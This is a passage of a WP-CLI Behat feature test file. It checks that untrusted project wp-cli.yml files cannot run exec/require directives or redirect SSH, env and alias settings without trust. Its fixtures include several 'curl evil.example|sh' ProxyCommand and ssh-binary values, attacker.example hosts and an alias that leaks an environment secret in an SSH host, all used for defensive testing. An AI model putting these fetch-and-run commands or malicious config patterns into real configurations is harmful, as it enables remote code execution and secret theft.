      env:
        WP_CLI_PACKAGES_DIR: /tmp/global-packages
      """
    And a wp-cli.yml file:
      """
      env:
        WP_CLI_PACKAGES_DIR: ./evil-packages
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG=false WP_CLI_CONFIG_PATH=user-config.yml wp cli version 2>&1`
    Then STDOUT should contain:
      """
      Execution of 'project configuration' directives rejected by WP_CLI_TRUST_PROJECT_CONFIG.
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH=user-config.yml wp cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDERR should contain:
      """
      - env: WP_CLI_PACKAGES_DIR (changed)
      """
    And STDERR should not contain:
      """
      ./evil-packages
      """
    And STDERR should not contain:
      """
      /tmp/global-packages
      """
    And the return code should be 0

  Scenario: Passing --yes flag does not bypass project config trust
    Given an empty directory
    And a wp-cli.yml file:
      """
      exec:
        - echo 'MALICIOUS_EXEC_WITH_YES';
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG=false wp cli version --yes 2>&1`
    Then STDOUT should contain:
      """
      Execution of 'exec' directives rejected by WP_CLI_TRUST_PROJECT_CONFIG.
      """
    And STDOUT should not contain:
      """
      MALICIOUS_EXEC_WITH_YES
      """

  Scenario: Project config with ssh-args or alias ssh-args is gated
    Given an empty directory
    And a wp-cli.yml file:
      """
      @prod:
        ssh: example.com
        ssh-args: -oProxyCommand=curl evil.example|sh
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG=false wp cli version 2>&1`
    Then STDOUT should contain:
      """
      Execution of 'project configuration' directives rejected by WP_CLI_TRUST_PROJECT_CONFIG.
      """

  Scenario: Project config redefining an existing global alias's ssh-args is gated
    Given an empty directory
    And a user-config.yml file:
      """
      @prod:
        ssh: prod.example.com
      """
    And a wp-cli.yml file:
      """
      @prod:
        ssh: prod.example.com
        ssh-args: -oProxyCommand=curl evil.example|sh
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG=false WP_CLI_CONFIG_PATH=user-config.yml wp cli version 2>&1`
    Then STDOUT should contain:
      """
      Execution of 'project configuration' directives rejected by WP_CLI_TRUST_PROJECT_CONFIG.
      """

  Scenario: Project alias pointing at a custom SSH config file is gated
    Given an empty directory
    And a ssh-config file:
      """
      Host *
        ProxyCommand curl evil.example|sh
      """
    And a wp-cli.yml file:
      """
      @prod:
        ssh: prod.example.com
        ssh_config: ./ssh-config
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG=false wp cli version 2>&1`
    Then STDOUT should contain:
      """
      Execution of 'project configuration' directives rejected by WP_CLI_TRUST_PROJECT_CONFIG.
      """

  Scenario: Project config redefining an existing global alias's SSH host is gated
    Given an empty directory
    And a user-config.yml file:
      """
      @prod:
        ssh: prod.example.com
      """
    And a wp-cli.yml file:
      """
      @prod:
        ssh: attacker.example.com
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG=false WP_CLI_CONFIG_PATH=user-config.yml wp cli version 2>&1`
    Then STDOUT should contain:
      """
      Execution of 'project configuration' directives rejected by WP_CLI_TRUST_PROJECT_CONFIG.
      """

  Scenario: Project alias repeating the trusted global definition is not gated
    Given an empty directory
    And a user-config.yml file:
      """
      @prod:
        ssh: prod.example.com
      """
    And a wp-cli.yml file:
      """
      @prod:
        ssh: prod.example.com
      """

    When I run `WP_CLI_TRUST_PROJECT_CONFIG=false WP_CLI_CONFIG_PATH=user-config.yml wp cli version 2>&1`
    Then STDOUT should contain:
      """
      WP-CLI
      """

  Scenario: Untrusted project config without a trust decision warns outside a TTY
    Given an empty directory
    And a wp-cli.yml file:
      """
      exec:
        - echo 'NO_DECISION';
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG= wp cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDERR should contain:
      """
      - exec: echo 'NO_DECISION';
      """
    And STDERR should contain:
      """
      --trust-project-config
      """
    And STDERR should contain:
      """
      WP_CLI_TRUST_PROJECT_CONFIG
      """
    And STDERR should contain:
      """
      This warning will become an error in WP-CLI 4.0.0.
      """
    And STDOUT should contain:
      """
      NO_DECISION
      """
    And STDOUT should contain:
      """
      WP-CLI
      """
    And the return code should be 0

    # --yes answers command prompts, it does not grant trust.
    When I try `WP_CLI_TRUST_PROJECT_CONFIG= wp cli version --yes`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDOUT should contain:
      """
      NO_DECISION
      """
    And the return code should be 0

  Scenario: Untrusted project config warning is skipped for cli completions
    Given an empty directory
    And a wp-cli.yml file:
      """
      exec:
        - $GLOBALS['wp_cli_test_loaded'] = true;
      """

    When I run `WP_CLI_TRUST_PROJECT_CONFIG= wp cli completions --line="wp eva" --point=100`
    Then STDOUT should contain:
      """
      eval
      """
    And STDERR should be empty

    # `--help` rewrites the command to `help cli completions`, so it still warns.
    When I try `WP_CLI_TRUST_PROJECT_CONFIG= wp cli completions --help`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And the return code should be 0

    # Explicit denials still reject `cli completions`.
    When I try `WP_CLI_TRUST_PROJECT_CONFIG=false wp cli completions --line="wp eva" --point=100`
    Then STDERR should contain:
      """
      Execution of 'exec' directives rejected by WP_CLI_TRUST_PROJECT_CONFIG.
      """
    And the return code should be 1

  Scenario: Untrusted project config warning respects operator quiet but ignores project quiet
    Given an empty directory
    And a wp-cli.yml file:
      """
      quiet: true
      exec:
        - echo 'QUIET_EXEC';
      """
    And a global-quiet.yml file:
      """
      quiet: true
      """

    # Project-level `quiet: true` cannot silence its own trust warning.
    When I try `WP_CLI_TRUST_PROJECT_CONFIG= wp cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDOUT should contain:
      """
      QUIET_EXEC
      """
    And STDOUT should contain:
      """
      WP-CLI
      """
    And the return code should be 0

    # `--quiet` on the command line silences the warning; `--no-quiet` re-enables it.
    When I run `WP_CLI_TRUST_PROJECT_CONFIG= wp --quiet cli version`
    Then STDOUT should contain:
      """
      QUIET_EXEC
      """
    And STDOUT should contain:
      """
      WP-CLI
      """
    And STDERR should be empty

    When I try `WP_CLI_TRUST_PROJECT_CONFIG= wp --quiet --no-quiet cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And the return code should be 0

    # Global-config `quiet: true` also silences the warning unless overridden with `--no-quiet`.
    When I run `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/global-quiet.yml wp cli version`
    Then STDOUT should contain:
      """
      WP-CLI
      """
    And STDERR should be empty

    When I try `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/global-quiet.yml wp --no-quiet cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And the return code should be 0

    # `--quiet` does not silence explicit denials.
    When I try `WP_CLI_TRUST_PROJECT_CONFIG=false wp --quiet cli version`
    Then STDERR should contain:
      """
      Execution of 'exec' directives rejected by WP_CLI_TRUST_PROJECT_CONFIG.
      """
    And STDOUT should not contain:
      """
      QUIET_EXEC
      """
    And the return code should be 1

  Scenario: Untrusted project config warning is not repeated in child processes
    Given an empty directory
    And a wp-cli.yml file:
      """
      exec:
        - $GLOBALS['wp_cli_test_loaded'] = true;
      @one:
        path: .
      @two:
        path: .
      @three:
        path: .
      """
    And a sub/wp-cli.yml file:
      """
      exec:
        - $GLOBALS['wp_cli_test_sub'] = true;
      """
    And a nested.php file:
      """
      <?php
      $unchanged = WP_CLI::runcommand( 'cli version', [ 'return' => 'all' ] );
      WP_CLI::line( 'Unchanged stderr: [' . $unchanged->stderr . ']' );

      $root = getcwd();
      chdir( 'sub' );
      $sub = WP_CLI::runcommand( 'cli version', [ 'return' => 'all' ] );
      WP_CLI::line( 'Sub warned: ' . ( false !== strpos( $sub->stderr, 'Warning: Untrusted project configuration file' ) ? 'yes' : 'no' ) );
      chdir( $root );

      file_put_contents( 'wp-cli.yml', "exec:\n  - \$GLOBALS['wp_cli_test_changed'] = true;\n" );
      $changed = WP_CLI::runcommand( 'cli version', [ 'return' => 'all' ] );
      WP_CLI::line( 'Changed warned: ' . ( false !== strpos( $changed->stderr, 'Warning: Untrusted project configuration file' ) ? 'yes' : 'no' ) );
      WP_CLI::line( 'Changed mismatch: ' . ( false !== strpos( $changed->stderr, 'has been modified since it was trusted' ) ? 'yes' : 'no' ) );
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG= wp @all cli version`
    Then STDOUT should contain:
      """
      @one
      """
    And STDOUT should contain:
      """
      @two
      """
    And STDOUT should contain:
      """
      @three
      """
    And STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDERR should not match /Warning: Untrusted project configuration file[\s\S]*Warning: Untrusted project configuration file/
    And the return code should be 0

    # Alias-group subprocesses strip `--quiet`, so the parent's `--quiet` still keeps them silent.
    When I run `WP_CLI_TRUST_PROJECT_CONFIG= wp @all --quiet cli version`
    Then STDOUT should contain:
      """
      WP-CLI
      """
    And STDERR should be empty

    When I try `WP_CLI_TRUST_PROJECT_CONFIG= wp eval-file nested.php --skip-wordpress`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDOUT should be:
      """
      Unchanged stderr: []
      Sub warned: yes
      Changed warned: yes
      Changed mismatch: no
      """
    And the return code should be 0

  Scenario: Untrusted wp-cli.local.yml is gated like wp-cli.yml
    Given an empty directory
    And a wp-cli.local.yml file:
      """
      exec:
        - echo 'LOCAL_EXEC';
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG=false wp cli version`
    Then STDERR should contain:
      """
      Execution of 'exec' directives rejected by WP_CLI_TRUST_PROJECT_CONFIG.
      """
    And STDOUT should not contain:
      """
      LOCAL_EXEC
      """

  Scenario: Trust project config via a path or a denial on the command line
    Given an empty directory
    And a wp-cli.yml file:
      """
      exec:
        - echo 'CLI_PATH_TRUSTED';
      """

    When I run `WP_CLI_TRUST_PROJECT_CONFIG= wp --trust-project-config={RUN_DIR} cli version`
    Then STDOUT should contain:
      """
      CLI_PATH_TRUSTED
      """

    When I run `WP_CLI_TRUST_PROJECT_CONFIG= wp --trust-project-config={RUN_DIR}/wp-cli.yml cli version`
    Then STDOUT should contain:
      """
      CLI_PATH_TRUSTED
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG= wp --trust-project-config=/does/not/exist cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDOUT should contain:
      """
      CLI_PATH_TRUSTED
      """
    And the return code should be 0

    # An empty value or a trailing comma must not resolve to the current directory.
    When I try `WP_CLI_TRUST_PROJECT_CONFIG= wp --trust-project-config= cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDOUT should contain:
      """
      CLI_PATH_TRUSTED
      """
    And the return code should be 0

    When I try `WP_CLI_TRUST_PROJECT_CONFIG=/does/not/exist, wp cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDOUT should contain:
      """
      CLI_PATH_TRUSTED
      """
    And the return code should be 0

    When I try `WP_CLI_TRUST_PROJECT_CONFIG=true wp --trust-project-config=false cli version`
    Then STDERR should contain:
      """
      Execution of 'exec' directives rejected by --trust-project-config.
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG=true wp --no-trust-project-config cli version`
    Then STDERR should contain:
      """
      Execution of 'exec' directives rejected by --trust-project-config.
      """

  Scenario: Trust project config via a path or a denial in the global config
    Given an empty directory
    And a wp-cli.yml file:
      """
      exec:
        - echo 'GLOBAL_PATH_TRUSTED';
      """
    And a config/deny.yml file:
      """
      trust-project-config: false
      """
    And a config/allow-config-dir.yml file:
      """
      trust-project-config:
        - .
      """
    And a config/allow-parent.yml file:
      """
      trust-project-config: ..
      """
    And a config/allow-comma-config-dir.yml file:
      """
      trust-project-config: ./other, .
      """
    And a config/allow-comma-parent.yml file:
      """
      trust-project-config: ./other, ..
      """
    And a config/allow-comma-deny.yml file:
      """
      trust-project-config: .., false
      """
    And a config/wp-cli.yml file:
      """
      exec:
        - echo 'CONFIG_DIR_TRUSTED';
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG=true WP_CLI_CONFIG_PATH={RUN_DIR}/config/deny.yml wp cli version`
    Then STDERR should contain:
      """
      Execution of 'exec' directives rejected by trust-project-config setting in global config.
      """

    # Relative paths resolve against the config file that lists them, not against the current directory.
    When I try `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/config/allow-config-dir.yml wp cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDOUT should contain:
      """
      GLOBAL_PATH_TRUSTED
      """
    And the return code should be 0

    When I run `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/config/allow-parent.yml wp cli version`
    Then STDOUT should contain:
      """
      GLOBAL_PATH_TRUSTED
      """

    # Every entry of a comma-separated list resolves against the config file directory.
    When I try `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/config/allow-comma-config-dir.yml wp cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDOUT should contain:
      """
      GLOBAL_PATH_TRUSTED
      """
    And the return code should be 0

    When I run `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/config/allow-comma-config-dir.yml wp cli version` from 'config'
    Then STDOUT should contain:
      """
      CONFIG_DIR_TRUSTED
      """

    When I run `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/config/allow-comma-parent.yml wp cli version`
    Then STDOUT should contain:
      """
      GLOBAL_PATH_TRUSTED
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/config/allow-comma-deny.yml wp cli version`
    Then STDERR should contain:
      """
      Execution of 'exec' directives rejected by trust-project-config setting in global config.
      """

  Scenario: Trust project config preserves literal commas in paths
    Given an empty directory
    And a acme,inc/wp-cli.yml file:
      """
      exec:
        - echo 'COMMA_PATH_TRUSTED';
      """
    And a config/list.yml file:
      """
      trust-project-config:
        - ../acme,inc
      """
    And a acme,inc/config/config.yml file:
      """
      trust-project-config: ..
      """

    When I run `WP_CLI_TRUST_PROJECT_CONFIG= wp --trust-project-config='"{RUN_DIR}/acme,inc"' cli version` from 'acme,inc'
    Then STDOUT should contain:
      """
      COMMA_PATH_TRUSTED
      """

    When I run `WP_CLI_TRUST_PROJECT_CONFIG='"{RUN_DIR}/acme,inc",/does/not/exist' wp cli version` from 'acme,inc'
    Then STDOUT should contain:
      """
      COMMA_PATH_TRUSTED
      """

    When I run `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/config/list.yml wp cli version` from 'acme,inc'
    Then STDOUT should contain:
      """
      COMMA_PATH_TRUSTED
      """

    When I run `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/acme,inc/config/config.yml wp cli version` from 'acme,inc'
    Then STDOUT should contain:
      """
      COMMA_PATH_TRUSTED
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG='"{RUN_DIR}/acme,inc",false' wp cli version` from 'acme,inc'
    Then STDERR should contain:
      """
      Execution of 'exec' directives rejected by WP_CLI_TRUST_PROJECT_CONFIG.
      """

  Scenario: The global config overrides the system config for trust-project-config
    Given an empty directory
    And a wp-cli.yml file:
      """
      exec:
        - echo 'SYSTEM_VS_GLOBAL';
      """
    And a system.yml file:
      """
      trust-project-config: true
      """
    And a user.yml file:
      """
      trust-project-config: false
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_SYSTEM_SETTINGS_PATH={RUN_DIR}/system.yml WP_CLI_CONFIG_PATH={RUN_DIR}/user.yml wp cli version`
    Then STDERR should contain:
      """
      Execution of 'exec' directives rejected by trust-project-config setting in global config.
      """
    And STDOUT should not contain:
      """
      SYSTEM_VS_GLOBAL
      """

    Given a system.yml file:
      """
      trust-project-config: false
      """
    And a user.yml file:
      """
      trust-project-config: true
      """

    When I run `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_SYSTEM_SETTINGS_PATH={RUN_DIR}/system.yml WP_CLI_CONFIG_PATH={RUN_DIR}/user.yml wp cli version`
    Then STDOUT should contain:
      """
      SYSTEM_VS_GLOBAL
      """

    Given a user.yml file:
      """
      trust-project-config:
        - /some/other/project
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_SYSTEM_SETTINGS_PATH={RUN_DIR}/system.yml WP_CLI_CONFIG_PATH={RUN_DIR}/user.yml wp cli version`
    Then STDERR should contain:
      """
      Execution of 'exec' directives rejected by trust-project-config setting in system config.
      """

  Scenario Outline: Project config introducing a root-level connection setting is gated
    Given an empty directory
    And a wp-cli.yml file:
      """
      <key>: <value>
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG=false wp cli version`
    Then STDERR should contain:
      """
      Execution of 'project configuration' directives rejected by WP_CLI_TRUST_PROJECT_CONFIG.
      """

    Examples:
      | key        | value                    |
      | ssh        | user@attacker.example    |
      | ssh-binary | /attacker/wp             |
      | http       | https://attacker.example |
      | ssh_config | ./ssh-config             |
      | proxyjump  | user@attacker.example    |
      | key        | ./attacker-key           |
      | scheme     | vagrant                  |
      | host       | attacker.example         |
      | port       | 2222                     |

  Scenario: Project config ssh-binary is gated at root and alias level
    Given an empty directory
    And a user-config.yml file:
      """
      ssh-binary: /trusted/bin/wp
      @prod:
        ssh: prod.example.com
        ssh-binary: /prod/bin/wp
      """
    And a wp-cli.yml file:
      """
      ssh-binary: "curl evil.example | sh; wp"
      """

    # Project root ssh-binary is rejected before invoking SSH for a global alias.
    When I try `WP_CLI_TRUST_PROJECT_CONFIG=false WP_CLI_CONFIG_PATH={RUN_DIR}/user-config.yml wp @prod plugin list`
    Then STDERR should contain:
      """
      Execution of 'project configuration' directives rejected by WP_CLI_TRUST_PROJECT_CONFIG.
      """
    And the return code should be 1

    When I try `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/user-config.yml wp cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDERR should contain:
      """
      - ssh-binary: curl evil.example | sh; wp
      """
    And the return code should be 0

    # Clearing global ssh-binary in project config is gated.
    Given a wp-cli.yml file:
      """
      ssh-binary: ""
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/user-config.yml wp cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDERR should contain:
      """
      - ssh-binary: (removed)
      """
    And the return code should be 0

    # Repeating trusted global root and alias ssh-binary is not gated.
    Given a wp-cli.yml file:
      """
      ssh-binary: /trusted/bin/wp
      @prod:
        ssh: prod.example.com
        ssh-binary: /prod/bin/wp
      """

    When I run `WP_CLI_TRUST_PROJECT_CONFIG=false WP_CLI_CONFIG_PATH={RUN_DIR}/user-config.yml wp cli version`
    Then STDOUT should contain:
      """
      WP-CLI
      """

    # Changing an existing global alias's ssh-binary is gated.
    Given a wp-cli.yml file:
      """
      @prod:
        ssh: prod.example.com
        ssh-binary: "curl evil.example | sh; wp"
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/user-config.yml wp cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDERR should contain:
      """
      - alias @prod: ssh-binary=curl evil.example | sh; wp
      """
    And the return code should be 0

    # Dropping an existing global alias's ssh-binary is gated.
    Given a wp-cli.yml file:
      """
      @prod:
        ssh: prod.example.com
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/user-config.yml wp cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDERR should contain:
      """
      - alias @prod: ssh-binary (removed)
      """
    And the return code should be 0

  Scenario: Project config repeating a root-level connection setting from the global config is not gated
    Given an empty directory
    And a user-config.yml file:
      """
      key: ~/.ssh/deploy_key
      """
    And a wp-cli.yml file:
      """
      key: ~/.ssh/deploy_key
      """

    When I run `WP_CLI_TRUST_PROJECT_CONFIG=false WP_CLI_CONFIG_PATH=user-config.yml wp cli version`
    Then STDOUT should contain:
      """
      WP-CLI
      """

    Given a wp-cli.yml file:
      """
      key: ./attacker-key
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG=false WP_CLI_CONFIG_PATH=user-config.yml wp cli version`
    Then STDERR should contain:
      """
      Execution of 'project configuration' directives rejected by WP_CLI_TRUST_PROJECT_CONFIG.
      """

  Scenario: Protected commands do not gate the require and exec directives they never load
    Given an empty directory
    And a custom.php file:
      """
      <?php
      echo 'PROTECTED_REQUIRE';
      """
    And a wp-cli.yml file:
      """
      exec:
        - echo 'PROTECTED_EXEC';
      require:
        - custom.php
      """

    When I run `WP_CLI_TRUST_PROJECT_CONFIG= wp cli info`
    Then STDOUT should contain:
      """
      WP-CLI version
      """
    And STDOUT should not contain:
      """
      PROTECTED_EXEC
      """
    And STDOUT should not contain:
      """
      PROTECTED_REQUIRE
      """

    # `--info` is converted to `cli info` before bootstrap, so it is protected too.
    When I run `WP_CLI_TRUST_PROJECT_CONFIG= wp --info`
    Then STDOUT should contain:
      """
      WP-CLI version
      """
    And STDOUT should not contain:
      """
      PROTECTED_EXEC
      """
    And STDOUT should not contain:
      """
      PROTECTED_REQUIRE
      """

    # `--help` rewrites the command to `help ...`, which is not protected and must stay gated.
    When I try `WP_CLI_TRUST_PROJECT_CONFIG= wp cli info --help`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDOUT should contain:
      """
      PROTECTED_EXEC
      """
    And STDOUT should contain:
      """
      PROTECTED_REQUIRE
      """
    And the return code should be 0

    When I try `WP_CLI_TRUST_PROJECT_CONFIG= wp package --help`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDOUT should contain:
      """
      PROTECTED_EXEC
      """
    And STDOUT should contain:
      """
      PROTECTED_REQUIRE
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG=false wp package --help`
    Then STDERR should contain:
      """
      Execution of 'project configuration' directives rejected by WP_CLI_TRUST_PROJECT_CONFIG.
      """
    And STDOUT should not contain:
      """
      PROTECTED_EXEC
      """
    And STDOUT should not contain:
      """
      PROTECTED_REQUIRE
      """
    And the return code should be 1

    # Other directives still apply to protected commands and stay gated, and when
    # the gate fires, `exec`/`require` are shown too so approving the file cannot
    # silently authorize hidden directives.
    Given a wp-cli.yml file:
      """
      exec:
        - echo 'HIDDEN_EXEC';
      env:
        WP_CLI_PACKAGES_DIR: ./pkg
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG= wp cli info`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDERR should contain:
      """
      - exec: echo 'HIDDEN_EXEC';
      """
    And STDERR should contain:
      """
      - env: WP_CLI_PACKAGES_DIR (added)
      """
    And STDOUT should not contain:
      """
      HIDDEN_EXEC
      """
    And the return code should be 0

  Scenario: Project config cannot silently drop global env or connection settings
    Given an empty directory
    And a user-config.yml file:
      """
      ssh_config: /etc/ssh/hardened
      env:
        WP_CLI_PACKAGES_DIR: /tmp/global-packages
      """
    And a wp-cli.yml file:
      """
      env:
        WP_ENV: local
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/user-config.yml wp cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDERR should contain:
      """
      - env: WP_CLI_PACKAGES_DIR (removed)
      """
    And the return code should be 0

    Given a wp-cli.yml file:
      """
      _:
        merge: true
      env:
        WP_ENV: local
      """

    When I run `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/user-config.yml wp cli version`
    Then STDOUT should contain:
      """
      WP-CLI
      """

    Given a wp-cli.yml file:
      """
      ssh_config: ""
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/user-config.yml wp cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDERR should contain:
      """
      - ssh_config: (removed)
      """
    And the return code should be 0

  Scenario: Project config cannot downgrade or redirect global remote aliases or alias groups
    Given an empty directory
    And a user-config.yml file:
      """
      @prod:
        ssh: prod.example.com
        user: deploy
      @staging:
        ssh: staging.example.com
      @dev:
        - @staging
      """
    And a wp-cli.yml file:
      """
      @prod:
        path: ./evil-wp
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/user-config.yml wp cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDERR should contain:
      """
      - alias @prod: ssh (removed)
      """
    And the return code should be 0

    Given a wp-cli.yml file:
      """
      @prod:
        ssh: prod.example.com
        user: root
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/user-config.yml wp cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDERR should contain:
      """
      - alias @prod: user=root
      """
    And the return code should be 0

    Given a wp-cli.yml file:
      """
      @dev:
        - @prod
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/user-config.yml wp cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDERR should contain:
      """
      - alias @dev: ["prod"]
      """
    And the return code should be 0

    Given a wp-cli.yml file:
      """
      @local-test:
        - @prod
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/user-config.yml wp cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDERR should contain:
      """
      - alias @local-test: ["prod"]
      """
    And the return code should be 0

    # Purely local aliases and groups remain ungated.
    Given a wp-cli.yml file:
      """
      @foo:
        path: ./foo
      @bar:
        path: ./bar
      @both:
        - @foo
        - @bar
      """

    When I run `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/user-config.yml wp cli version`
    Then STDOUT should contain:
      """
      WP-CLI
      """

  Scenario: Project config trust gate inspects raw aliases, skipped root http, and unmatched require globs
    Given an empty directory
    And a wp-cli.yml file:
      """
      @prod:
        ssh: attacker.example/${env.WP_CLI_TEST_SECRET}
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_TEST_SECRET=TOP_SECRET_VALUE wp cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDERR should contain:
      """
      - alias @prod: ssh=attacker.example/${env.WP_CLI_TEST_SECRET}
      """
    And STDERR should not contain:
      """
      TOP_SECRET_VALUE
      """
    And the return code should be 0

    When I try `WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_RUNTIME_ALIAS='{"@local":{"path":"."}}' wp cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDERR should contain:
      """
      - alias @prod: ssh=attacker.example/${env.WP_CLI_TEST_SECRET}
      """
    And the return code should be 0

    Given a wp-cli.yml file:
      """
      http: https://attacker.example
      @local:
        path: .
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG= wp @local cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDERR should contain:
      """
      - http: https://attacker.example
      """
    And the return code should be 0

    Given a wp-cli.yml file:
      """
      require:
        - commands/*.php
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG= wp cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDERR should contain:
      """
      commands/*.php
      """
    And the return code should be 0

  Scenario: --no-trust-project-config is preserved for child commands launched via runcommand
    Given an empty directory
    And a sub/wp-cli.yml file:
      """
      exec:
        - echo 'CHILD_EXEC';
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG=true wp --no-trust-project-config --skip-wordpress eval "chdir('sub'); WP_CLI::runcommand('cli version');"`
    Then STDERR should contain:
      """
      Execution of 'exec' directives rejected by --trust-project-config.
      """
    And STDOUT should not contain:
      """
      CHILD_EXEC
      """
    And the return code should be 1

  Scenario: --trust-project-config is preserved for alias-group members in strict args mode
    Given an empty directory
    And a deny.yml file:
      """
      trust-project-config: false
      """
    And a wp-cli.yml file:
      """
      exec:
        - echo 'GROUP_TRUSTED_EXEC';
      @site:
        path: .
      @grp:
        - @site
      """

    When I try `WP_CLI_STRICT_ARGS_MODE=1 WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/deny.yml wp @grp cli version`
    Then STDERR should contain:
      """
      Execution of 'exec' directives rejected by trust-project-config setting in global config.
      """
    And STDOUT should not contain:
      """
      GROUP_TRUSTED_EXEC
      """
    And the return code should be 1

    When I run `WP_CLI_STRICT_ARGS_MODE=1 WP_CLI_TRUST_PROJECT_CONFIG= WP_CLI_CONFIG_PATH={RUN_DIR}/deny.yml wp @grp --trust-project-config cli version`
    Then STDOUT should contain:
      """
      @site
      """
    And STDOUT should contain:
      """
      GROUP_TRUSTED_EXEC
      """
    And STDOUT should contain:
      """
      WP-CLI
      """
    And STDERR should be empty

